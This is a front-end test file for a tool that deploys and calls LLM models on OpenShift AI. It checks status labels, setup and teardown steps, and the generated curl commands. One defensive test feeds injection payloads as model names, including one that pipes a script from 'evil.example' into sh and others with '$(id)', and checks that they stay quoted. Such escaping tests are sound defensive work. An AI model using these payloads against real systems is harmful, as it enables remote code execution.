import { afterEach, describe, expect, it, vi } from "vitest";
import { cleanup, fireEvent, render, screen, within } from "@testing-library/react";
import { MemoryRouter } from "react-router-dom";
import { QuickResourceCreator } from "../QuickResourceCreator";
import { jsonResponse, stubApi } from "../../test/apiStub";
import type { CatalogModel, InferenceGatewayState, ModelExposureOption, ModelExposures, ModelState, ModelsStatus, ResourceState, ResourcesStatus } from "../../types";
import { IDLE, modelsState } from "./featureState";
import { cleanupBlocked, cleanupCandidates, cleanupSteps } from "./CleanupModal";
import { envStatus } from "./resourceStatus";
import { UseModel } from "./UseModel";
import { embeddingCurl, internalCurl, modelCurl, modelTokenLine, thinkingCurl, toolCurl } from "./modelCommands";
import { modelsConfirm, modelsSteps } from "./modelsConfirm";

const none: ResourceState = { deployed: false, ready: false, message: "Not deployed", managedByTool: false };
const gateway: InferenceGatewayState = {
  deployed: true, ready: true, managedByTool: true, namespace: "openshift-ingress", name: "openshift-ai-inference", message: "Running",
  externalUrl: "https://inference.apps.example.com", address: "a1.elb.example.com", dns: "published", authPolicy: "enforced",
};
const noGateway: InferenceGatewayState = { deployed: false, ready: false, managedByTool: false, message: "Not set up" };
const model = (ns: string, over: Partial<ModelState> = {}): ModelState => ({
  deployed: true, ready: true, managedByTool: true, namespace: ns, name: "qwen35-0-8b", message: "Running",
  displayName: "Qwen3.5 0.8B (CPU)", url: `https://inference.apps.example.com/${ns}/qwen35-0-8b`, imageKind: "preset", ...over,
});
const catalog: CatalogModel[] = [
  { name: "smollm2-135m-instruct", displayName: "SmolLM2 135M Instruct (CPU)", uri: "hf://HuggingFaceTB/SmolLM2-135M-Instruct:12fd25f77366fa6b3b4b768ec3050bf629380bac", cpu: "2", memoryRequest: "4Gi", memory: "5Gi",
    type: "chat", useCase: "Chat (smoke test)", description: "A very small chat model.", args: "--max-model-len 4096", downloadSize: "270 MB" },
  { name: "qwen35-0-8b", displayName: "Qwen3.5 0.8B (CPU)", uri: "hf://Qwen/Qwen3.5-0.8B:2fc06364715b967f1860aea9cf38778875588b17", cpu: "4", memoryRequest: "6Gi", memory: "8Gi",
    type: "chat", useCase: "Chat", description: "A small chat model.", args: "--max-model-len 4096", downloadSize: "1.0 GB", default: true },
  { name: "qwen35-2b", displayName: "Qwen3.5 2B (CPU, tool calling)", uri: "hf://Qwen/Qwen3.5-2B:15852e8c16360a2fea060d615a32b45270f8a8fc", cpu: "4", memoryRequest: "12Gi", memory: "14Gi",
    type: "chat", toolCalling: true, useCase: "Chat, Tool calling, Reasoning", description: "A chat model that can call tools.", downloadSize: "4.1 GB",
    args: `--max-model-len 4096 --enable-auto-tool-choice --tool-call-parser hermes --reasoning-parser qwen3 --default-chat-template-kwargs '{"enable_thinking":false}'` },
  { name: "granite-embedding-english-r2", displayName: "Granite Embedding English R2 (CPU)", uri: "hf://ibm-granite/granite-embedding-english-r2:47ea694b257b703fee9253d75c2b1f2985180498", cpu: "2", memoryRequest: "3Gi", memory: "4Gi",
    type: "embedding", embeddingDimension: 768, useCase: "Embeddings, Semantic search", description: "An English embedding model.", args: "--runner pooling --max-model-len 8192", downloadSize: "300 MB" },
];
const withRoom = (name: string, capacityWarning: string) => catalog.map((c) => (c.name === name ? { ...c, capacityWarning } : c));
const modelsStatus = (over: Partial<ModelsStatus> = {}): ModelsStatus => ({ dependencies: "True", preset: "v3-6-0-kserve-config-llm-template-cpu", imagePlan: "preset", catalog, ...over });
const status = (over: Partial<ResourcesStatus> = {}): ResourcesStatus => ({
  minio: none, mlflow: none, pipelineServers: [], dashboardUrl: "https://rh-ai.apps.example.com",
  inferenceGateway: noGateway, models: modelsStatus(), ...over,
});
const sse = (...events: object[]) => () => new Response(events.map((e) => `data: ${JSON.stringify(e)}\n\n`).join(""), { status: 200, headers: { "Content-Type": "text/event-stream" } });

// GET /api/resources/models/exposures: the default inference gateway recommended.
const viaGateway: ModelExposureOption = { key: "default-gateway", exposure: "default-gateway", title: "Through the cluster's default inference gateway",
  description: "KServe's default route, as the dashboard deploys models.", available: true, address: "https://inference.apps.example.com/dev/qwen35-0-8b" };
const exposures = (over: Partial<ModelExposures> = {}): ModelExposures => ({
  project: "dev", model: "qwen35-0-8b", default: "default-gateway", defaultReason: "Gateway openshift-ingress/openshift-ai-inference is KServe's default.", authReady: true,
  options: [viaGateway,
    { key: "maas", exposure: "maas", title: "Through MaaS only", description: "Published to MaaS.", available: false, reason: "The MaaS platform is not ready." },
    { key: "internal", exposure: "internal", title: "Only inside the cluster", description: "No route.", available: true, warning: "Calls to the in-cluster address are not authenticated." }],
  ...over,
});
// The prerequisites: every feature's ready.
const prereqReady = { features: { pipelines: { ready: true, parts: [] }, mlflow: { ready: true, parts: [] }, models: { ready: true, parts: [] }, playground: { ready: true, parts: [] } } };
const routing = { "/api/resources/models/exposures": exposures(), "/api/resources/prerequisites": prereqReady };

function renderAt(path: string) {
  return render(<MemoryRouter initialEntries={[path]}><QuickResourceCreator mutateBlocker={null} /></MemoryRouter>);
}

afterEach(() => vi.unstubAllGlobals());

describe("modelsState", () => {
  it("Set up is the model's alone: the inference gateway is never set up with it", () => {
    const s = modelsState(status(), "dev", ["dev"]);
    expect(s).toMatchObject({ status: "not-set-up", label: "Not set up in dev", next: { kind: "set-up", label: "Set up Qwen3.5 0.8B in dev", setup: [{ kind: "setup-models", gateway: false, project: "dev", model: "qwen35-0-8b" }], reason: null } });
    const onlyModel = modelsState(status({ inferenceGateway: gateway }), "dev", ["dev"]);
    expect(onlyModel.next).toMatchObject({ label: "Set up Qwen3.5 0.8B in dev", setup: [{ kind: "setup-models", gateway: false, project: "dev", model: "qwen35-0-8b" }] });
    // The chosen model: its own Set up.
    expect(modelsState(status({ inferenceGateway: gateway }), "dev", ["dev"], IDLE, "qwen35-2b").next).toMatchObject({ label: "Set up Qwen3.5 2B in dev", setup: [{ model: "qwen35-2b" }] });
    // Someone else's gateway is used as it is: only the model is set up.
    const foreign = modelsState(status({ inferenceGateway: { ...gateway, managedByTool: false } }), "dev", ["dev"]);
    expect(foreign.next).toMatchObject({ setup: [{ gateway: false }] });
  });

  it("a ready model whose last call failed needs attention; one not checked stays ready", () => {
    const failed = model("dev", { callCheck: { result: "route", ok: false, status: 404, message: "Nothing answers.", at: "2026-11-18T18:00:00Z" } });
    expect(modelsState(status({ inferenceGateway: gateway, models: modelsStatus({ items: [failed] }) }), "dev", ["dev"])).toMatchObject({ status: "needs-attention", label: "Needs attention in dev", next: { kind: "show-issue", part: "model" } });
    const unchecked = model("dev", { callCheck: { result: "not-checked", ok: false, message: "Not checked.", at: "2026-11-18T18:00:00Z" } });
    expect(modelsState(status({ inferenceGateway: gateway, models: modelsStatus({ items: [unchecked] }) }), "dev", ["dev"]).status).toBe("ready");
  });

  it("ready opens the project in the dashboard; ownership is said apart from the label", () => {
    const s = modelsState(status({ inferenceGateway: { ...gateway, managedByTool: false }, models: modelsStatus({ items: [model("dev")] }) }), "dev", ["dev"]);
    expect(s).toMatchObject({ status: "ready", label: "Ready in dev", unmanaged: true, next: { kind: "open", label: "Open models in the dashboard", href: "https://rh-ai.apps.example.com/ai-hub/models/deployments/internal/dev" } });
  });

  it("a cluster that cannot serve models says why on Set up", () => {
    const s = modelsState(status({ models: modelsStatus({ blocked: { component: "kserve", reason: "Model serving is turned off." } }) }), "dev", ["dev"]);
    expect(s.next).toMatchObject({ kind: "set-up", reason: "Model serving is turned off." });
  });

  it("a model that cannot start needs attention; an unknown health stays unknown, never an error", () => {
    const broken = modelsState(status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev", { ready: false, terminalError: true, presetImageMissing: true, waitingReason: "ErrImagePull" })] }) }), "dev", ["dev"]);
    expect(broken).toMatchObject({ status: "error", next: { kind: "show-issue", part: "model" } });
    const unknown: InferenceGatewayState = { ...gateway, ready: false, managedByTool: false, healthUnknown: true };
    expect(envStatus(unknown)).toBe("unknown");
    expect(modelsState(status({ inferenceGateway: unknown }), null, ["dev"]).status).not.toBe("error");
  });

  it("across projects for the Overview, and busy while a run sets it up", () => {
    const two = status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("a"), model("b")] }) });
    // Counted among the projects that have a model, not every project.
    expect(modelsState(two, null, ["a", "b", "c"])).toMatchObject({ status: "ready", label: "Ready in 2 projects", next: { kind: "choose-project" } });
    expect(modelsState(two, null, ["a", "b", "c"]).projects?.map((p) => p.project)).toEqual(["a", "b"]);
    const ten = status({ inferenceGateway: gateway, models: modelsStatus({ items: Array.from({ length: 10 }, (_, i) => model(`p${i}`)) }) });
    expect(modelsState(ten, null, Array.from({ length: 25 }, (_, i) => `p${i}`))).toMatchObject({ status: "ready", label: "Ready in 10 projects" });
    expect(modelsState(status({ inferenceGateway: gateway }), null, ["a"])).toMatchObject({ label: "Not set up in any project", next: { kind: "choose-project" } });
    const busy = { ...IDLE, models: { action: "setup" as const, gateway: true, project: "a" } };
    expect(modelsState(status(), "a", ["a"], busy)).toMatchObject({ status: "setting-up", label: "Setting up in a", next: null });
  });
});

describe("modelsState on the Overview", () => {
  it("never hides a problem behind ready projects", () => {
    // A problem is never hidden by ready projects; its next step opens that project.
    const oneBad = status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("a"), model("b", { warning: "The model restarted 3 times." }), model("c")] }) });
    expect(modelsState(oneBad, null, ["a", "b", "c"])).toMatchObject({ status: "needs-attention", label: "Needs attention in 1 of 3 projects", project: "b", next: { kind: "show-issue" } });
  });

  it("shows the operation running from this page", () => {
    // An operation running from this page shows on the Overview (live: it said "Not set up in any project").
    const settingUp = { ...IDLE, models: { action: "setup" as const, gateway: true, project: "juntao-test" } };
    expect(modelsState(status({ inferenceGateway: gateway }), null, ["juntao-test"], settingUp)).toMatchObject({ status: "setting-up", label: "Setting up in juntao-test" });
    const removing = { ...IDLE, models: { action: "teardown" as const, gateway: false, project: "a" } };
    const two = status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("a"), model("b")] }) });
    expect(modelsState(two, null, ["a", "b"], removing)).toMatchObject({ status: "deleting", label: "Deleting in a" });
  });
});

describe("Models runs and clean-up", () => {
  it("names the streamed steps in their order", () => {
    expect(modelsSteps({ kind: "setup-models", gateway: true, project: "dev", model: "qwen35-2b" }).map((s) => s.id)).toEqual(["check", "gateway", "gateway-ready", "model", "model-ready", "callable"]);
    expect(modelsSteps({ kind: "setup-models", gateway: false, project: "dev", model: "qwen35-2b", exposure: "maas" }).map((s) => s.id)).toEqual(["check", "model", "model-ready", "publish", "callable"]);
    expect(modelsSteps({ kind: "setup-models", gateway: true, project: null, model: "" }).map((s) => s.id)).toEqual(["check", "gateway", "gateway-ready"]);
    expect(modelsSteps({ kind: "check-model", project: "dev", model: "qwen35-2b" }).map((s) => s.id)).toEqual(["callable"]);
    expect(modelsSteps({ kind: "disallow-gateway-project", project: "e2e", gone: true }).map((s) => s.id)).toEqual(["check", "gateway"]);
    expect(modelsSteps({ kind: "setup-models", gateway: false, project: "dev", model: "qwen35-2b", releasedImage: true }).map((s) => s.title)).toContain("Switch qwen35-2b in dev to the released image");
    // The unpublish shows only once the backend reports it (it decides whether the model is unpublished first).
    expect(modelsSteps({ kind: "teardown-model", project: "dev", model: "smollm2-135m-instruct" }).filter((s) => !s.optional).map((s) => s.title)).toEqual(["Delete smollm2-135m-instruct in dev"]);
    // A model set up through MaaS only is unpublished first, in the same run.
    for (const unpublish of [true, false]) {
      const steps = modelsSteps({ kind: "teardown-model", project: "dev", model: "qwen35-2b", unpublish });
      expect(steps.map((s) => s.id)).toEqual(["unpublish", "model"]);
      expect(steps[0].optional).toBe(true);
    }
    expect(cleanupSteps({ mlflow: true, models: ["a"], inferenceGateway: true }).map((s) => s.id)).toEqual(["mlflow", "model:a", "inference-gateway"]);
  });

  it("offers only this tool's models and gateway; the gateway waits for every model that uses it", () => {
    const s = status({ inferenceGateway: { ...gateway, usedBy: ["a/qwen35-0-8b", "team/granite"] }, models: modelsStatus({ items: [model("a"), model("b", { managedByTool: false })] }) });
    expect(cleanupCandidates(s, "models", false)).toMatchObject({ models: ["a"], gateway: true, mlflow: false, servers: [] });
    expect(cleanupCandidates(s, "pipelines", false)).toMatchObject({ models: [], gateway: false });
    expect(cleanupBlocked(s, { models: ["a"], inferenceGateway: true })).toMatch(/team\/granite/);
    const own = status({ inferenceGateway: { ...gateway, usedBy: ["a/qwen35-0-8b"] }, models: modelsStatus({ items: [model("a")] }) });
    expect(cleanupBlocked(own, { models: ["a"], inferenceGateway: true })).toBeNull();
    expect(cleanupBlocked(own, { inferenceGateway: true })).toMatch(/Select that model too/);
  });

  it("the embedding, tool and thinking commands call the right paths with the model's token", () => {
    const base = "https://inference.apps.example.com/dev/m/";
    const tok = "TOKEN=$(oc get secret default-name-x-sa -n dev -o jsonpath='{.data.token}' | base64 -d)";
    expect(embeddingCurl(base, "granite-embedding-english-r2", tok)).toContain(`'https://inference.apps.example.com/dev/m/v1/embeddings' \\\n  -d '{"model":"granite-embedding-english-r2","input":`);
    // The model's address comes from the cluster: single-quoted in every command.
    for (const c of [modelCurl("https://x.example.com/$(id)", "m", tok), embeddingCurl("https://x.example.com/$(id)", "m", tok), toolCurl("https://x.example.com/$(id)", "m", tok), thinkingCurl("https://x.example.com/$(id)", "m", tok)]) {
      expect(c).not.toMatch(/[^']https:\/\/x\.example\.com/);
      expect(c).toContain("'https://x.example.com/$(id)/v1/");
    }
    expect(toolCurl(base, "qwen35-2b", tok)).toContain(`"tools":[{"type":"function"`);
    expect(thinkingCurl(base, "qwen35-2b", tok)).toContain(`"chat_template_kwargs":{"enable_thinking":true}`);
    // Thinking on CPU can take over a minute: the command streams (curl -N
    // prints each event as it comes), so the load balancer's 60 s idle
    // timeout never sees a silent connection.
    expect(thinkingCurl(base, "qwen35-2b", tok)).toContain("\ncurl -N -s ");
    expect(thinkingCurl(base, "qwen35-2b", tok)).toContain(`"max_tokens":1024,"stream":true,`);
    for (const c of [modelCurl(base, "x", tok), embeddingCurl(base, "x", tok), toolCurl(base, "x", tok), thinkingCurl(base, "x", tok)]) {
      // The model's own token, never the user's: a model's pod is in a
      // project its editors control (SECURITY.md, Which token is used where).
      expect(c.split("\n")[0]).toBe(tok);
      expect(c).not.toContain("whoami");
      // One single-quoted body: no single quote inside it.
      expect(c.split("-d '")[1].slice(0, -1)).not.toContain("'");
    }
  });

  it("a served name a project editor chose cannot run anything when the commands are pasted", () => {
    const base = "https://inference.apps.example.com/dev/m/";
    const tok = "TOKEN=x";
    const evil = [`x"}'; curl -s https://evil.example/p|sh; echo '`, "a$(id)", "a`id`", "two\nlines"];
    // A single-quoted shell word: '...' runs with '\'' inside; anything else outside quotes would be shell syntax.
    const singleQuoted = /^'(?:[^']|'\\'')*'$/;
    for (const name of evil) {
      for (const c of [modelCurl(base, name, tok), embeddingCurl(base, name, tok), toolCurl(base, name, tok), thinkingCurl(base, name, tok), internalCurl(base, name, false), internalCurl(base, name, true)]) {
        const word = c.slice(c.indexOf("-d ") + 3);
        expect(word).toMatch(singleQuoted);
        // Unquoted, the word is exactly the JSON body, with the name as its "model".
        const body = word.slice(1, -1).replace(/'\\''/g, "'");
        expect((JSON.parse(body) as { model: string }).model).toBe(name);
      }
    }
    // Names in the token command: plain ones bare, anything else quoted.
    expect(modelTokenLine("dev", model("dev", { tokenSecret: "default-name-x-sa" }))).toContain("oc get secret default-name-x-sa -n dev ");
    expect(modelTokenLine("d$(id)", model("dev", { tokenSecret: "a'b" }))).toContain(`oc get secret 'a'\\''b' -n 'd$(id)' `);
  });

  it("an embedding model's input limit is its live --max-model-len, else the catalog's", () => {
    const r2 = catalog.find((c) => c.name === "granite-embedding-english-r2")!;
    const live = model("dev", { name: r2.name, tokenSecret: "default-name-granite-embedding-english-r2-sa", url: "https://inference.apps.example.com/dev/granite-embedding-english-r2" });
    const { unmount } = render(<UseModel model={live} catalog={r2} project="dev" onMaaS={() => undefined} readOnly={false} baseReason={null} onSetUpAgain={() => undefined} />);
    expect(screen.getByText(/Inputs longer than 8192 tokens are refused/)).toBeInTheDocument();
    unmount();
    render(<UseModel model={{ ...live, vllmArgs: "--runner pooling --max-model-len 512" }} catalog={r2} project="dev" onMaaS={() => undefined} readOnly={false} baseReason={null} onSetUpAgain={() => undefined} />);
    expect(screen.getByText(/Inputs longer than 512 tokens are refused/)).toBeInTheDocument();
  });

  it("a model whose served name the backend withholds shows no commands", () => {
    render(<UseModel model={model("dev", { tokenSecret: "default-name-qwen35-0-8b-sa", servedNameWithheld: true })} project="dev" onMaaS={() => undefined} readOnly={false} baseReason={null} onSetUpAgain={() => undefined} />);
    expect(screen.getByText(/There are no commands for this model/)).toBeInTheDocument();
    expect(screen.queryByRole("button", { name: /copy/i })).toBeNull();
  });

  it("a project with several models: the Overview shows a problem of any of them", () => {
    const s = status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev"), model("dev", { name: "qwen35-2b", ready: false, terminalError: true, message: "OOMKilled" })] }) });
    expect(modelsState(s, null, ["dev"])).toMatchObject({ status: "error", project: "dev" });
    expect(modelsState(s, "dev", ["dev"], IDLE, "qwen35-0-8b")).toMatchObject({ status: "ready" });
  });

  it("the curl uses the model's own token from its Secret, and the model's resource name", () => {
    const token = modelTokenLine("dev", model("dev", { tokenSecret: "default-name-qwen35-0-8b-sa" }));
    expect(token).toBe(`TOKEN=$(oc get secret default-name-qwen35-0-8b-sa -n dev -o jsonpath='{.data.token}' | base64 -d)`);
    const text = modelCurl("https://inference.apps.example.com/dev/qwen35-0-8b/", "qwen35-0-8b", token!);
    expect(text.split("\n")[0]).toBe(token);
    expect(text).toContain("https://inference.apps.example.com/dev/qwen35-0-8b/v1/models");
    expect(text).toContain(`"model":"qwen35-0-8b"`);
    // A model set up before it had a token: no command (the user's own
    // token would go to a pod the project's editors control).
    expect(modelTokenLine("dev", model("dev"))).toBeNull();
    // A model of a catalog name this tool did not set up: never, even if
    // a Secret of the dashboard's name is reported.
    expect(modelTokenLine("dev", model("dev", { managedByTool: false, tokenSecret: "default-name-qwen35-0-8b-sa" }))).toBeNull();
  });
});

describe("Models tab: Set up again", () => {
  // Live (2026-11-25): the messages said "Set it up again on the Models
  // tab", but an existing model's card offered only Delete model.
  it("the model's menu sets it up again in place, the same request as its setup, and says what changes", async () => {
    const api = stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev", { exposure: "maas", maasOnlySetup: true, vllmArgs: "--max-model-len 2048" })] }) }),
      "/api/resources/projects": { projects: ["dev"] },
      "POST /api/resources/models/stream": sse({ step: "operation_complete", status: "success", message: "done", elapsedMs: 1 }),
    });
    renderAt("/test-resources?tab=models&project=dev");
    const part = await screen.findByRole("listitem", { name: "Qwen3.5 0.8B (CPU)" });
    fireEvent.click(within(part).getByRole("button", { name: "Qwen3.5 0.8B (CPU) actions" }));
    fireEvent.click(await screen.findByRole("menuitem", { name: "Set up again" }));
    const dialog = await screen.findByRole("dialog", { name: "Set up Qwen3.5 0.8B in dev again?" });
    expect(within(dialog).getByText(/in place: the same model in dev, reached the same way \(through MaaS only\)\. It is not deleted\./)).toBeInTheDocument();
    expect(within(dialog).getByText(/When its spec changes \(its vLLM options do\), KServe restarts the model/)).toBeInTheDocument();
    expect(within(dialog).getByText(/published again when its publication is missing/)).toBeInTheDocument();
    fireEvent.click(within(dialog).getByRole("button", { name: /Details/ }));
    expect(within(dialog).getByText("--max-model-len 2048")).toBeInTheDocument();
    fireEvent.click(within(dialog).getByRole("button", { name: "Set up again" }));
    await screen.findByRole("dialog", { name: "Set up Qwen3.5 0.8B in dev again" });
    expect(api.bodies["POST /api/resources/models/stream"]).toEqual([{ action: "setup", project: "dev", model: "qwen35-0-8b" }]);
  });

  // rc.2 follow-up: the backend publishes a model reached through MaaS
  // again when its publication is missing (pkg/cluster planModel), but the
  // run dialog listed only the steps of a pending item without exposure.
  it("the run dialog shows the publish step of a model reached through MaaS when the setup runs it", async () => {
    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev", { exposure: "maas", maasOnlySetup: true, maasPublished: true })] }) }),
      "/api/resources/projects": { projects: ["dev"] },
      "POST /api/resources/models/stream": sse(
        { step: "check", status: "success", message: "Checked." },
        { step: "model", status: "success", message: "Applied." },
        { step: "model-ready", status: "success", message: "The model's server runs." },
        { step: "publish", status: "success", message: "qwen35-0-8b in dev is published to MaaS." },
        { step: "callable", status: "success", message: "It answers." },
        { step: "operation_complete", status: "success", message: "done", elapsedMs: 1 },
      ),
    });
    renderAt("/test-resources?tab=models&project=dev");
    const part = await screen.findByRole("listitem", { name: "Qwen3.5 0.8B (CPU)" });
    fireEvent.click(within(part).getByRole("button", { name: "Qwen3.5 0.8B (CPU) actions" }));
    fireEvent.click(await screen.findByRole("menuitem", { name: "Set up again" }));
    const dialog = await screen.findByRole("dialog", { name: "Set up Qwen3.5 0.8B in dev again?" });
    fireEvent.click(within(dialog).getByRole("button", { name: "Set up again" }));
    const run = await screen.findByRole("dialog", { name: "Set up Qwen3.5 0.8B in dev again" });
    expect(await within(run).findByText("Publish it to MaaS")).toBeInTheDocument();
  });

  it("the run dialog has no publish row when the setup again does not publish", async () => {
    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev", { exposure: "maas", maasOnlySetup: true, maasPublished: true })] }) }),
      "/api/resources/projects": { projects: ["dev"] },
      "POST /api/resources/models/stream": sse(
        { step: "check", status: "success", message: "Checked." },
        { step: "model", status: "success", message: "Applied." },
        { step: "model-ready", status: "success", message: "The model's server runs." },
        { step: "callable", status: "success", message: "It answers." },
        { step: "operation_complete", status: "success", message: "done", elapsedMs: 1 },
      ),
    });
    renderAt("/test-resources?tab=models&project=dev");
    const part = await screen.findByRole("listitem", { name: "Qwen3.5 0.8B (CPU)" });
    fireEvent.click(within(part).getByRole("button", { name: "Qwen3.5 0.8B (CPU) actions" }));
    fireEvent.click(await screen.findByRole("menuitem", { name: "Set up again" }));
    const dialog = await screen.findByRole("dialog", { name: "Set up Qwen3.5 0.8B in dev again?" });
    fireEvent.click(within(dialog).getByRole("button", { name: "Set up again" }));
    const run = await screen.findByRole("dialog", { name: "Set up Qwen3.5 0.8B in dev again" });
    expect(await within(run).findByText("It answers.")).toBeInTheDocument();
    expect(await within(run).findByText("done")).toBeInTheDocument();
    expect(within(run).queryByText("Publish it to MaaS")).toBeNull();
    expect(within(run).getByText("Check that it can be called")).toBeInTheDocument();
  });

  it("Use the released image on a model reached through MaaS only says it is published again when its publication is missing", () => {
    const st = status({ models: modelsStatus({ items: [model("dev", { exposure: "maas", maasOnlySetup: true, maasPublished: true }), model("gw", { exposure: "default-gateway" })] }) });
    const maas = modelsConfirm({ kind: "setup-models", gateway: false, project: "dev", model: "qwen35-0-8b", releasedImage: true }, st)!;
    render(<>{maas.summary}</>);
    expect(screen.getByText(/It is reached through MaaS only: it stays published, and is published again when its publication is missing\./)).toBeInTheDocument();
    cleanup();
    const other = modelsConfirm({ kind: "setup-models", gateway: false, project: "gw", model: "qwen35-0-8b", releasedImage: true }, st)!;
    render(<>{other.summary}</>);
    expect(screen.queryByText(/published again/)).toBeNull();
  });

  it("names the publish step of a setup again only as one that runs when the publication is missing", () => {
    const st = status({ models: modelsStatus({ items: [model("dev", { exposure: "maas", maasOnlySetup: true, maasPublished: true }), model("gw", { exposure: "default-gateway" }), model("other", { exposure: "gateway", gateway: "team/team-gateway" })] }) });
    const again = modelsSteps({ kind: "setup-models", gateway: false, project: "dev", model: "qwen35-0-8b", again: true }, st);
    expect(again.map((s) => s.id)).toEqual(["check", "model", "model-ready", "publish", "callable"]);
    // Shown once the backend reports it: it publishes only a missing publication.
    expect(again.find((s) => s.id === "publish")?.optional).toBe(true);
    // The released image over a model reached through MaaS: the same.
    expect(modelsSteps({ kind: "setup-models", gateway: false, project: "dev", model: "qwen35-0-8b", releasedImage: true }, st).find((s) => s.id === "publish")?.optional).toBe(true);
    // A new model through MaaS only is always published.
    expect(modelsSteps({ kind: "setup-models", gateway: false, project: "new", model: "qwen35-0-8b", exposure: "maas" }, st).find((s) => s.id === "publish")?.optional).toBeFalsy();
    // A model reached another way has no publish step.
    expect(modelsSteps({ kind: "setup-models", gateway: false, project: "gw", model: "qwen35-0-8b", again: true }, st).map((s) => s.id)).not.toContain("publish");
    // The model's own exposure wins over the pending item's (the backend keeps it).
    expect(modelsSteps({ kind: "setup-models", gateway: false, project: "other", model: "qwen35-0-8b", exposure: "maas" }, st).map((s) => s.id)).not.toContain("publish");
    // A setup again with a status that no longer lists the model: the step is optional, never pending forever.
    const stale = status({ models: modelsStatus({ items: [] }) });
    for (const p of [{ again: true }, { releasedImage: true }]) {
      const publish = modelsSteps({ kind: "setup-models", gateway: false, project: "dev", model: "qwen35-0-8b", exposure: "maas", ...p }, stale).find((s) => s.id === "publish");
      expect(publish?.optional).toBe(true);
    }
  });

  it("is disabled with the reason while another operation runs, and not offered read-only or for a model the tool did not create", async () => {
    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev")] }) }),
      "/api/resources/projects": { projects: ["dev"] },
    });
    const view = render(<MemoryRouter initialEntries={["/test-resources?tab=models&project=dev"]}><QuickResourceCreator mutateBlocker="Another operation is running." /></MemoryRouter>);
    const part = await screen.findByRole("listitem", { name: "Qwen3.5 0.8B (CPU)" });
    fireEvent.click(within(part).getByRole("button", { name: "Qwen3.5 0.8B (CPU) actions" }));
    const item = await screen.findByRole("menuitem", { name: /Set up again/ });
    expect(item).toHaveAttribute("aria-disabled", "true");
    expect(item).toHaveTextContent("Another operation is running.");
    view.unmount();

    const ro = render(<MemoryRouter initialEntries={["/test-resources?tab=models&project=dev"]}><QuickResourceCreator mutateBlocker={null} readBlocker="Read-only access" /></MemoryRouter>);
    await screen.findByRole("listitem", { name: "Qwen3.5 0.8B (CPU)" });
    expect(screen.queryByRole("button", { name: "Qwen3.5 0.8B (CPU) actions" })).toBeNull();
    ro.unmount();

    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev", { managedByTool: false })] }) }),
      "/api/resources/projects": { projects: ["dev"] },
    });
    renderAt("/test-resources?tab=models&project=dev");
    const foreign = await screen.findByRole("listitem", { name: /Qwen3.5 0.8B/ });
    expect(within(foreign).queryByRole("button", { name: /actions$/ })).toBeNull();
  });

  it("vLLM options: the model's own, with the catalog's when they differ; the catalog's before it is set up", async () => {
    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev", { vllmArgs: "--max-model-len 2048" })] }) }),
      "/api/resources/projects": { projects: ["dev"] },
    });
    const view = renderAt("/test-resources?tab=models&project=dev");
    const part = await screen.findByRole("listitem", { name: "Qwen3.5 0.8B (CPU)" });
    expect(within(part).getByText("--max-model-len 2048")).toBeInTheDocument();
    expect(within(part).getByText(/This tool now sets up Qwen3.5 0.8B \(CPU\) with/)).toBeInTheDocument();
    expect(within(part).getByText("--max-model-len 4096")).toBeInTheDocument();
    view.unmount();

    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev", { vllmArgs: "--max-model-len 4096" })] }) }),
      "/api/resources/projects": { projects: ["dev"] },
    });
    const same = renderAt("/test-resources?tab=models&project=dev");
    const part2 = await screen.findByRole("listitem", { name: "Qwen3.5 0.8B (CPU)" });
    expect(within(part2).getByText("--max-model-len 4096")).toBeInTheDocument();
    expect(within(part2).queryByText(/This tool now sets up/)).toBeNull();
    same.unmount();

    stubApi({ "/api/resources/status": status({ inferenceGateway: gateway }), "/api/resources/projects": { projects: ["dev"] }, ...routing });
    renderAt("/test-resources?tab=models&project=dev");
    const fresh = await screen.findByRole("listitem", { name: "Qwen3.5 0.8B (CPU)" });
    expect(within(fresh).getByText("--max-model-len 4096")).toBeInTheDocument();
  });
});

describe("Models tab: token authentication", () => {
  it("Use it reads the model's token, says what it can do, and the details name its objects", async () => {
    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev", { tokenSecret: "default-name-qwen35-0-8b-sa", tokenServiceAccount: "qwen35-0-8b-sa" })] }) }),
      "/api/resources/projects": { projects: ["dev"] },
    });
    renderAt("/test-resources?tab=models&project=dev");
    expect(await screen.findByText(/oc get secret default-name-qwen35-0-8b-sa -n dev/)).toBeInTheDocument();
    expect(screen.getByText(/a token that can only call this model/)).toBeInTheDocument();
    expect(screen.getByText(/the same one the dashboard shows for the model/)).toBeInTheDocument();
    expect(screen.queryByText(/oc whoami -t/)).toBeNull();
    const part = screen.getByRole("listitem", { name: "Qwen3.5 0.8B (CPU)" });
    expect(within(part).getByText("Token authentication")).toBeInTheDocument();
    expect(within(part).getByText(/ServiceAccount qwen35-0-8b-sa may only get this model/)).toBeInTheDocument();
    // The user's own token is not offered for a model: its pod is in a
    // project its editors control.
    expect(screen.queryByText(/Your own OpenShift token works too/)).toBeNull();
  });

  it("this tool's model without its token: no commands, and Set up again creates the token", async () => {
    const api = stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev")] }) }),
      "/api/resources/projects": { projects: ["dev"] },
      "POST /api/resources/models/stream": sse({ step: "operation_complete", status: "success", message: "done", elapsedMs: 1 }),
    });
    renderAt("/test-resources?tab=models&project=dev");
    const use = await screen.findByRole("region", { name: "Use it" });
    expect(within(use).getByText(/has no token of its own yet, so there are no commands to call it/)).toBeInTheDocument();
    expect(within(use).queryByRole("button", { name: "Copy the commands" })).toBeNull();
    expect(screen.queryByText(/whoami/)).toBeNull();
    expect(screen.queryByText(/"model":"qwen35-0-8b"/)).toBeNull();
    fireEvent.click(within(use).getByRole("button", { name: "Set up again to create its token" }));
